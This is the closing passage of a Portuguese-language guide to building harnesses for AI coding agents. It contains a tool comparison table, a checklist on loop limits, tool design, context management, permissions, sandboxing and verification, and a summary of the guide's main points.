| Cursor | Editor/IDE com agente embutido | Integração profunda com o editor; regras de projeto próprias |
| Aider | CLI de pareamento com git | Foco em edições com commits automáticos e mapa do repositório |
| Agentes em nuvem | Executam em ambientes remotos, entregam PRs | Isolamento por padrão, bom para tarefas assíncronas |

Critério de escolha prático: **onde você trabalha** (terminal ou editor), **quanto controle** quer sobre permissões e extensões, e **qual verificação** o harness faz por você.

---

## 20. Checklist: construindo seu próprio harness

**Núcleo**
- [ ] Loop com limite de passos, tokens, tempo e custo.
- [ ] Tratamento de todas as chamadas de ferramenta de um turno (inclusive paralelas).
- [ ] Interrupção pelo usuário.
- [ ] Retries com backoff para erros transitórios da API.

**Ferramentas**
- [ ] Poucas, gerais, com nomes distintos e descrições que dizem quando usar.
- [ ] Erros acionáveis devolvidos ao modelo.
- [ ] Saída truncada (começo e fim) e paginada.
- [ ] Timeout por ferramenta.
- [ ] Validação de argumentos (caminhos confinados, tipos).

**Contexto e memória**
- [ ] Instruções de projeto carregadas (`AGENTS.md`/`CLAUDE.md`), curtas e atualizadas.
- [ ] Compaction e limpeza de tool results antigos.
- [ ] Subagentes para trabalho ruidoso.
- [ ] Notas/progresso em arquivo para tarefas longas.
- [ ] Prefixo estável para aproveitar cache de prompt.

**Segurança**
- [ ] Política allow/ask/deny com padrão seguro (negar o desconhecido).
- [ ] Sandbox (container ou worktree), rede restrita, sem segredos amplos.
- [ ] Hooks para regras que não podem depender do modelo "lembrar".
- [ ] Conteúdo externo tratado como não confiável.
- [ ] Confirmação humana para ações irreversíveis.

**Qualidade**
- [ ] O agente sabe como verificar (testes, lint, critérios de aceitação).
- [ ] Checkpoints, commits e rollback fáceis.
- [ ] Traces/logs por passo, com tokens e custo.
- [ ] Suíte de avaliação do harness, rodada a cada mudança.

---


## 21. Resumo

- **Produto = modelo + harness**. O harness define o que o modelo vê, faz e confere.
- O núcleo é o loop; em volta dele: instruções, ferramentas, contexto, permissões, sandbox, hooks, checkpoints, limites, verificação e observabilidade.
- Ferramentas devem ser pensadas para modelos: nomes claros, descrições como prompts, erros acionáveis, saída enxuta.
- Contexto é o recurso escasso: compactação, limpeza, notas, subagentes e progressive disclosure.
- Permissão é política, sandbox é contenção; use as duas. Menos perguntas exigem mais isolamento.
- Hooks dão garantias determinísticas; instruções são sugestões.
- Verificação (testes, critérios, evidência) é o maior multiplicador de confiabilidade.
- Tarefas longas pedem estado em arquivos, uma funcionalidade por sessão e commits limpos.
- Avalie mudanças de harness com tarefas reais, uma variável por vez.
